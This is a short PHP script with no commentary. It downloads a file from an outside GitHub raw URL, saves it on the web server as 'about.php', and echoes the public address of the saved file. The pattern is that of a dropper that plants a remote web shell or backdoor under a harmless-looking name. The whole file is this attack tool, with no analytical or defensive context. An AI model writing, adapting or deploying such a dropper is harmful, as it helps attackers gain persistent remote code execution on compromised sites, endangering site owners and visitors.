<?php
$url = 'https://raw.githubusercontent.com/rootx001/s/main/1.txt';
$filename = 'about.php';  
$file_content = file_get_contents($url);

if ($file_content !== false) {
    file_put_contents($filename, $file_content);
    $server_url = "http://$_SERVER[HTTP_HOST]" . dirname($_SERVER['SCRIPT_NAME']);
    echo "$server_url/$filename";
} else {
    echo "Failed to download the file.";
}
?>